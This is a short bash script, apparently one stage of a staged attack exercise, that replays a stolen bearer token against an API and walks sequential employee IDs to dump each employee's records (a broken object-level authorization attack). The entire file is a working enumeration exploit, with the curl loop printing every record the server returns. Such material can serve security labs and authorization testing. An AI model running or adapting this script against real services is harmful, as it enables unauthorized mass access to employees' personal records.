#!/usr/bin/env bash
# Enumerates employee records on api-server by replaying a stolen
# token against sequential employee_id values (stage 5, BOLA / C2).
#
# Usage: bola_enum.sh <stolen_token> <api_server_host> [first_id] [last_id]

set -euo pipefail

TOKEN="${1:?usage: bola_enum.sh <token> <api_server_host> [first_id] [last_id]}"
API_HOST="${2:?usage: bola_enum.sh <token> <api_server_host> [first_id] [last_id]}"
FIRST_ID="${3:-100}"
LAST_ID="${4:-160}"

for id in $(seq "$FIRST_ID" "$LAST_ID"); do
  resp=$(curl --noproxy "*" -s -o /tmp/bola_resp.json -w "%{http_code}" \
    -H "Authorization: Bearer ${TOKEN}" \
    "http://${API_HOST}:5000/api/v1/employees/${id}/records" || true)
  if [ "$resp" = "200" ]; then
    echo "[+] employee_id=${id}"
    cat /tmp/bola_resp.json
    echo
  fi
done
